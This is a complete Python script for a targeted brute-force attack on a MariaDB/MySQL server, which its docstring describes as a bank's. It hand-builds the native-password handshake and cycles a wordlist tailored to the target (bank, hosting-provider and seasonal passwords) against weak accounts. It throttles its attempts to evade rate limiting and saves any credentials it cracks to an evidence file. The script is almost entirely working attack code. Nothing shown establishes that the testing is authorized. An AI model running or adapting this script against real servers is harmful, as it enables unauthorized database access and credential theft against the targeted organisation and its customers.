#!/usr/bin/env python3
"""
Targeted MySQL Brute Force
Targets weak accounts (test, guest) on the banks' MariaDB
Uses mysql_native_password authentication protocol
"""

import socket
import struct
import hashlib
import binascii
import time
import sys

TARGET = "10.0.0.1"
PORT = 3306
TIMEOUT = 10

# Targeted users - weakest first
USERS = ["test", "guest", "user", "web"]

# Common weak passwords for test/guest/dev accounts
PASSWORDS = [
    "", "test", "test123", "test1234", "testing", "Testing123",
    "guest", "guest123", "guest1234", "Guest123",
    "user", "user123", "user1234", "User123",
    "web", "web123", "web1234",
    "password", "password1", "password123", "Password1", "Password123",
    "123456", "1234567", "12345678", "123456789",
    "admin", "admin123", "admin1234", "Admin123",
    "root", "root123", "toor",
    "abc123", "qwerty", "letmein", "welcome",
    "monkey", "dragon", "master", "login",
    "pass", "pass123", "pass1234",
    "target", "targetbank", "target123", "Target123", "TargetBank",
    "[cohosted1]", "[cohosted1]", "[cohosted1]123", "[cohosted1]123",
    "[cohosted2]", "[cohosted2]", "[cohosted2]123", "[cohosted2]123",
    "bank", "bank123", "Bank123", "banking",
    "country", "Country123",
    "cpanel", "cpanel123", "Cpanel123",
    "mysql", "mysql123", "Mysql123", "mariadb",
    "server", "server123", "Server123",
    "techno", "hostingmsp", "HostingMSP123",
    "default", "changeme", "P@ssw0rd", "P@ssword1",
    "Summer2025", "Winter2025", "Spring2026", "Winter2026",
    "Qwerty123", "!@#$%^&*", "iloveyou",
    "1q2w3e4r", "1qaz2wsx", "qwerty123",
    "trustno1", "sunshine", "princess",
    "football", "shadow", "michael", "1234",
    "access", "hello", "charlie", "donald",
    "baseball", "letmein", "superman",
    "Test@123", "Guest@123", "User@123",
    "Pa$$w0rd", "p@ssw0rd", "passw0rd",
]

def mysql_native_auth(password, salt):
    """MySQL native password authentication hash"""
    if not password:
        return b''
    hash1 = hashlib.sha1(password.encode()).digest()
    hash2 = hashlib.sha1(hash1).digest()
    hash3 = hashlib.sha1(salt + hash2).digest()
    return bytes(a ^ b for a, b in zip(hash3, hash1))

def try_login(username, password):
    """Attempt MySQL login, return (success, error_msg)"""
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(TIMEOUT)

    try:
        sock.connect((TARGET, PORT))

        # Read server greeting
        data = sock.recv(4096)
        if len(data) < 4:
            return False, "No greeting"

        # Parse greeting
        pkt_len = struct.unpack('<I', data[0:3] + b'\x00')[0]
        pkt_seq = data[3]

        # Find protocol version and server version
        proto = data[4]
        # Server version is null-terminated string starting at byte 5
        ver_end = data.index(b'\x00', 5)

        # Connection ID (4 bytes after version null)
        conn_id_start = ver_end + 1
        conn_id = struct.unpack('<I', data[conn_id_start:conn_id_start+4])[0]

        # Auth plugin data part 1 (8 bytes)
        salt_start = conn_id_start + 4
        salt1 = data[salt_start:salt_start + 8]

        # Skip filler, capability flags, charset, status, extended caps, auth len, reserved
        # Auth plugin data part 2 starts after reserved bytes
        # For MariaDB 10.6, the salt continues later in the packet
        # Find it by looking for the rest after the reserved bytes

        # More robust: find auth-plugin-data-part-2
        # It's at offset salt_start + 8 + 1 + 2 + 1 + 2 + 2 + 2 + 1 + 10 = salt_start + 29
        salt2_start = salt_start + 8 + 1 + 2 + 1 + 2 + 2 + 2 + 1 + 10
        if salt2_start < len(data):
            # Read until null byte
            salt2_end = data.index(b'\x00', salt2_start) if b'\x00' in data[salt2_start:salt2_start+13] else salt2_start + 12
            salt2 = data[salt2_start:salt2_end]
        else:
            salt2 = b''

        full_salt = salt1 + salt2

        # Build auth response
        auth_hash = mysql_native_auth(password, full_salt)

        # Build handshake response packet
        # Client capabilities
        cap_flags = (
            0x0001 |  # CLIENT_LONG_PASSWORD
            0x0200 |  # CLIENT_PROTOCOL_41
            0x8000 |  # CLIENT_SECURE_CONNECTION
            0x00080000 |  # CLIENT_PLUGIN_AUTH
            0x0008 |  # CLIENT_NO_SCHEMA
            0x0040 |  # CLIENT_CONNECT_WITH_DB... no, skip this
            0x00200000  # CLIENT_PLUGIN_AUTH_LENENC_CLIENT_DATA
        )

        # Build the packet payload
        payload = bytearray()
        payload += struct.pack('<I', cap_flags)  # client capabilities
        payload += struct.pack('<I', 16777216)   # max packet size
        payload += bytes([0x21])                 # charset utf8
        payload += b'\x00' * 23                  # reserved

        # Username (null-terminated)
        payload += username.encode() + b'\x00'

        # Auth response (length-encoded)
        payload += bytes([len(auth_hash)]) + auth_hash

        # Plugin name
        payload += b'mysql_native_password\x00'

        # Wrap in MySQL packet
        pkt = struct.pack('<I', len(payload))[0:3] + bytes([1]) + payload
        sock.send(pkt)

        # Read response
        resp = sock.recv(4096)
        if len(resp) < 5:
            return False, "No response"

        # Check response type
        resp_type = resp[4]

        if resp_type == 0x00:  # OK packet
            return True, "LOGIN SUCCESS!"
        elif resp_type == 0xff:  # Error packet
            error_code = struct.unpack('<H', resp[5:7])[0]
            # Error message starts after '#XXXXX' (5 bytes state)
            if len(resp) > 13:
                error_msg = resp[13:].decode('utf-8', errors='replace').strip('\x00')
            else:
                error_msg = resp[7:].decode('utf-8', errors='replace').strip('\x00')
            return False, f"Error {error_code}: {error_msg}"
        elif resp_type == 0xfe:  # Auth switch
            return False, "Auth switch requested"
        else:
            return False, f"Unknown response: 0x{resp_type:02x}"

    except socket.timeout:
        return False, "Connection timeout"
    except ConnectionRefusedError:
        return False, "Connection refused"
    except ConnectionResetError:
        return False, "Connection reset (rate limited?)"
    except Exception as e:
        return False, str(e)
    finally:
        sock.close()

# Main
print("=" * 70)
print("  TARGETED MYSQL BRUTE FORCE")
print(f"  Target: {TARGET}:{PORT} (MariaDB 10.6.24)")
print(f"  Users:  {', '.join(USERS)}")
print(f"  Passwords: {len(PASSWORDS)} candidates")
print("=" * 70)

total_attempts = 0
start_time = time.time()
blocked = False

for username in USERS:
    if blocked:
        print(f"\n[!] Rate limited - waiting 60 seconds before trying next user...")
        time.sleep(60)
        blocked = False

    print(f"\n[*] Targeting user: '{username}' ({len(PASSWORDS)} passwords)")
    print(f"    ", end="", flush=True)

    for i, password in enumerate(PASSWORDS):
        total_attempts += 1
        pwd_display = password if password else "(empty)"

        success, msg = try_login(username, password)

        if success:
            elapsed = time.time() - start_time
            print(f"\n\n{'!'*70}")
            print(f"  [+] CREDENTIALS FOUND!")
            print(f"  Username: {username}")
            print(f"  Password: {pwd_display}")
            print(f"  Attempts: {total_attempts}")
            print(f"  Time:     {elapsed:.1f}s")
            print(f"{'!'*70}")
            print(f"\n  Connect with:")
            print(f"  mysql -h {TARGET} -u {username} -p'{password}'")

            # Save to file
            with open('evidence/17_mysql_creds.txt', 'a') as f:
                f.write(f"[{time.strftime('%Y-%m-%d %H:%M:%S')}] "
                        f"FOUND: {username}:{password} on {TARGET}:3306\n")

            # Don't stop - try more users
            break

        elif "reset" in msg.lower() or "refused" in msg.lower():
            print(f"\n[!] Connection blocked after {i+1} attempts on '{username}'")
            blocked = True
            break
        elif "timeout" in msg.lower():
            print("T", end="", flush=True)
            time.sleep(5)  # Back off on timeout
        else:
            # Normal auth failure
            if i % 20 == 0:
                print(".", end="", flush=True)
            # Rate limit ourselves to avoid being blocked
            time.sleep(1.5)  # ~40 attempts per minute

    else:
        print(f"\n[-] No valid password found for '{username}'")

elapsed = time.time() - start_time
print(f"\n\n{'='*70}")
print(f"  SCAN COMPLETE")
print(f"  Total attempts: {total_attempts}")
print(f"  Time elapsed:   {elapsed:.1f}s")
print(f"  Average rate:   {total_attempts/max(elapsed,1):.1f} attempts/sec")
print(f"{'='*70}")
